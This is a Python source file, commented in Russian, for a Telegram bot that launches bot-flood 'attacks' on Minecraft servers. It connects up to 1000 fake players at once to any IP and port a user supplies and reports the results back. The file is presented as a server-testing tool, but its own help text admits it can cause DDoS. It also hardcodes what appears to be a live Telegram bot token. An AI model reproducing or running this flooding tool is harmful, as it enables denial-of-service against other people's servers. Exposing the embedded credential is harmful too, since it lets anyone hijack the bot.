#!/usr/bin/env python3
# telegram_mc_bot.py
# Полная версия Telegram бота для Minecraft в одном файле

import logging
import asyncio
import threading
import time
import socket
from concurrent.futures import ThreadPoolExecutor, as_completed
from telegram import Update
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes
from minecraft.networking.connection import Connection
from minecraft.networking.packets import serverbound, clientbound

# Настройка логирования
logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# Токен вашего Telegram бота (получите у @BotFather)
BOT_TOKEN = "7865871145:AAFjNM2m5ERRpczBqeKliBNwpjcRZ_Rcg2k"


class MinecraftBotController:
    def __init__(self):
        self.MINECRAFT_1_12_2_VERSION = 340
        self.active = True

    def check_server(self, host: str, port: int) -> bool:
        """Проверка доступности сервера"""
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(5)
            result = sock.connect_ex((host, port))
            sock.close()
            return result == 0
        except:
            return False

    def run_bot(self, bot_id: int, host: str, port: int, wait_time: int) -> bool:
        """Запуск одного бота"""
        if not self.active:
            return False

        try:
            username = f"Bot{bot_id}"
            print(f"[{username}] Подключение к {host}:{port}...")

            # Создаем соединение
            connection = Connection(
                host,
                port=port,
                username=username,
                allowed_versions=[self.MINECRAFT_1_12_2_VERSION]
            )

            # Флаг подключения
            connected = False

            # Обработчики пакетов
            def on_join_game(packet):
                nonlocal connected
                connected = True
                print(f"[{username}] ✓ Успешно подключился")

            def on_disconnect(packet):
                nonlocal connected
                connected = False
                print(f"[{username}] ✗ Отключен")

            connection.register_packet_listener(on_join_game, clientbound.play.JoinGamePacket)
            connection.register_packet_listener(on_disconnect, clientbound.play.DisconnectPacket)

            # Подключаемся
            connection.connect()

            # Ждем подключения
            start_time = time.time()
            while time.time() - start_time < 10 and self.active:
                if connected:
                    break
                try:
                    connection.read_packet(timeout=0.1)
                except:
                    pass
                time.sleep(0.1)

            if not connected:
                try:
                    connection.disconnect()
                except:
                    pass
                return False

            # Отправляем сообщение
            try:
                chat_packet = serverbound.play.ChatPacket()
                chat_packet.message = "привет"
                connection.write_packet(chat_packet)
                print(f"[{username}] 💬 Отправил сообщение")
            except Exception as e:
                print(f"[{username}] Ошибка отправки: {e}")

            # Ждем указанное время
            print(f"[{username}] ⏳ Ожидание {wait_time} секунд...")
            wait_start = time.time()
            while time.time() - wait_start < wait_time and self.active:
                if not connected:
                    break
                try:
                    connection.read_packet(timeout=0.5)
                except:
                    pass
                time.sleep(0.1)

            # Отключаемся
            try:
                connection.disconnect()
                print(f"[{username}] ✅ Отключился")
            except:
                pass

            return True

        except Exception as e:
            print(f"[Bot{bot_id}] Ошибка: {e}")
            return False

    def run_attack(self, host: str, port: int, num_bots: int, wait_time: int) -> dict:
        """Запуск массовой атаки"""
        self.active = True

        try:
            print(f"🔍 Проверка сервера {host}:{port}...")
            if not self.check_server(host, port):
                return {
                    'success': False,
                    'error': 'Сервер недоступен'
                }

            print(f"🎯 Запуск атаки: {host}:{port}, ботов: {num_bots}, время: {wait_time}сек")

            successful = 0
            failed = 0
            start_time = time.time()

            # Запускаем ботов
            max_workers = min(15, num_bots)
            print(f"🔄 Одновременных подключений: {max_workers}")

            with ThreadPoolExecutor(max_workers=max_workers) as executor:
                futures = {
                    executor.submit(self.run_bot, i + 1, host, port, wait_time): i + 1
                    for i in range(num_bots)
                }

                for future in as_completed(futures):
                    if not self.active:
                        break
                    try:
                        if future.result(timeout=wait_time + 30):
                            successful += 1
                        else:
                            failed += 1
                    except:
                        failed += 1

                    # Прогресс
                    total = successful + failed
                    if total % 10 == 0:
                        print(f"📊 Прогресс: {total}/{num_bots} ({total / num_bots * 100:.1f}%)")

            total_time = time.time() - start_time
            success_rate = (successful / num_bots) * 100 if num_bots > 0 else 0

            result = {
                'success': True,
                'successful': successful,
                'failed': failed,
                'total_time': total_time,
                'success_rate': success_rate
            }

            print(f"✅ Атака завершена: {successful} успешных, {failed} неудачных")
            return result

        except Exception as e:
            print(f"❌ Ошибка атаки: {e}")
            return {
                'success': False,
                'error': str(e)
            }
        finally:
            self.active = False

    def stop_attack(self):
        """Остановка атаки"""
        self.active = False
        print("🛑 Атака остановлена")


class MinecraftTelegramBot:
    def __init__(self):
        self.active_attacks = {}
        self.controller = MinecraftBotController()

    async def start(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Обработчик команды /start"""
        user = update.effective_user
        welcome_text = f"""
🤖 Привет, {user.first_name}!

Я бот для тестирования Minecraft серверов.

📋 Доступные команды:
/start - показать это сообщение
/attack - запустить атаку ботами
/status - показать статус атаки
/stop - остановить все атаки
/help - справка

Пример использования:
1. /attack
2. Затем введите данные сервера в формате:
   IP:PORT КОЛИЧЕСТВО_БОТОВ ВРЕМЯ

   Например: 26.247.164.56:59426 50 20
        """
        await update.message.reply_text(welcome_text)

    async def help(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Обработчик команды /help"""
        help_text = """
📖 Справка по использованию бота:

🔹 Запуск атаки:
/attack
Затем введите: IP:PORT КОЛИЧЕСТВО_БОТОВ ВРЕМЯ

🔹 Примеры:
26.247.164.56:59426 50 20
- IP: 26.247.164.56
- PORT: 59426  
- Ботов: 50
- Время: 20 секунд

localhost:25565 10 30
- Локальный сервер
- 10 ботов
- 30 секунд

⚠️ Внимание:
- Не используйте на чужих серверах без разрешения
- Большое количество ботов может привести к DDOS
- Используйте только для тестирования своих серверов
        """
        await update.message.reply_text(help_text)

    async def attack(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Обработчик команды /attack"""
        user_id = update.effective_user.id

        if user_id in self.active_attacks:
            await update.message.reply_text("⚠️ У вас уже есть активная атака! Используйте /stop чтобы остановить.")
            return

        await update.message.reply_text("""
🎯 Запуск атаки Minecraft ботами!

Введите данные сервера в формате:
`IP:PORT КОЛИЧЕСТВО_БОТОВ ВРЕМЯ`

📝 Пример:
`26.247.164.56:59426 50 20`

Где:
- `IP:PORT` - адрес сервера
- `КОЛИЧЕСТВО_БОТОВ` - число ботов (1-1000)
- `ВРЕМЯ` - время в секундах (1-300)

Введите данные:
        """, parse_mode='Markdown')

        context.user_data['waiting_for_attack'] = True

    async def handle_attack_params(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Обработка параметров атаки"""
        user_id = update.effective_user.id
        text = update.message.text.strip()

        if not context.user_data.get('waiting_for_attack'):
            return

        context.user_data['waiting_for_attack'] = False

        try:
            # Парсим ввод пользователя
            parts = text.split()
            if len(parts) != 3:
                await update.message.reply_text("❌ Неправильный формат! Используйте: IP:PORT КОЛИЧЕСТВО_БОТОВ ВРЕМЯ")
                return

            # Парсим IP и порт
            if ':' in parts[0]:
                host, port_str = parts[0].split(':', 1)
                port = int(port_str)
            else:
                host = parts[0]
                port = 25565  # порт по умолчанию

            num_bots = int(parts[1])
            wait_time = int(parts[2])

            # Проверяем ограничения
            if num_bots < 1 or num_bots > 1000:
                await update.message.reply_text("❌ Количество ботов должно быть от 1 до 1000")
                return

            if wait_time < 1 or wait_time > 300:
                await update.message.reply_text("❌ Время должно быть от 1 до 300 секунд")
                return

            # Сохраняем параметры атаки
            attack_params = {
                'host': host,
                'port': port,
                'num_bots': num_bots,
                'wait_time': wait_time,
                'status': 'starting',
                'thread': None
            }

            self.active_attacks[user_id] = attack_params

            await update.message.reply_text(f"""
✅ Параметры приняты!

📊 Параметры атаки:
├── Сервер: {host}:{port}
├── Ботов: {num_bots}
└── Время: {wait_time} сек.

🔄 Запускаю атаку...
            """)

            # Запускаем атаку в отдельном потоке
            attack_thread = threading.Thread(
                target=self._run_attack,
                args=(user_id, host, port, num_bots, wait_time, update.effective_chat.id),
                daemon=True
            )
            attack_thread.start()

            attack_params['thread'] = attack_thread
            attack_params['status'] = 'running'

        except ValueError as e:
            await update.message.reply_text(f"❌ Ошибка в данных! Убедитесь, что числа введены правильно.")
        except Exception as e:
            await update.message.reply_text(f"❌ Неожиданная ошибка: {e}")

    def _run_attack(self, user_id: int, host: str, port: int, num_bots: int, wait_time: int, chat_id: int):
        """Запуск атаки в отдельном потоке"""
        try:
            # Запускаем атаку
            result = self.controller.run_attack(host, port, num_bots, wait_time)

            # Отправляем результат в Telegram
            asyncio.run(self._send_attack_result(chat_id, result))

        except Exception as e:
            logger.error(f"Ошибка в потоке атаки: {e}")
            asyncio.run(self._send_attack_result(chat_id, {
                'success': False,
                'error': str(e)
            }))
        finally:
            # Удаляем атаку из активных
            if user_id in self.active_attacks:
                del self.active_attacks[user_id]

    async def _send_attack_result(self, chat_id: int, result: dict):
        """Отправка результата атаки"""
        try:
            app = Application.builder().token(BOT_TOKEN).build()

            if result['success']:
                message = f"""
✅ Атака завершена!

📊 Результаты:
├── Успешных подключений: {result['successful']}
├── Неудачных: {result['failed']}
├── Общее время: {result['total_time']:.1f} сек
└── Успешность: {result['success_rate']:.1f}%
                """
            else:
                message = f"""
❌ Атака не удалась!

Ошибка: {result.get('error', 'Неизвестная ошибка')}
                """

            await app.bot.send_message(chat_id=chat_id, text=message)
        except Exception as e:
            logger.error(f"Ошибка отправки результата: {e}")

    async def status(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Показать статус атаки"""
        user_id = update.effective_user.id

        if user_id in self.active_attacks:
            attack = self.active_attacks[user_id]
            await update.message.reply_text(f"""
📊 Статус атаки:

├── Сервер: {attack['host']}:{attack['port']}
├── Ботов: {attack['num_bots']}
├── Время: {attack['wait_time']} сек.
└── Статус: {attack['status']}
            """)
        else:
            await update.message.reply_text("ℹ️ У вас нет активных атак. Используйте /attack чтобы начать.")

    async def stop(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Остановить все атаки"""
        user_id = update.effective_user.id

        if user_id in self.active_attacks:
            self.controller.stop_attack()
            del self.active_attacks[user_id]
            await update.message.reply_text("🛑 Атака остановлена!")
        else:
            await update.message.reply_text("ℹ️ Нет активных атак для остановки.")

    async def handle_message(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Обработка обычных сообщений"""
        if context.user_data.get('waiting_for_attack'):
            await self.handle_attack_params(update, context)
        else:
            await update.message.reply_text("🤔 Используйте /help для просмотра доступных команд")


def main():
    """Запуск бота"""
    # Создаем приложение
    application = Application.builder().token(BOT_TOKEN).build()

    # Создаем экземпляр бота
    mc_bot = MinecraftTelegramBot()

    # Добавляем обработчики
    application.add_handler(CommandHandler("start", mc_bot.start))
    application.add_handler(CommandHandler("help", mc_bot.help))
    application.add_handler(CommandHandler("attack", mc_bot.attack))
    application.add_handler(CommandHandler("status", mc_bot.status))
    application.add_handler(CommandHandler("stop", mc_bot.stop))
    application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, mc_bot.handle_message))

    # Запускаем бота
    print("🤖 Бот запущен!")
    print("📱 Перейдите в Telegram и найдите своего бота")
    application.run_polling()


if __name__ == "__main__":
    main()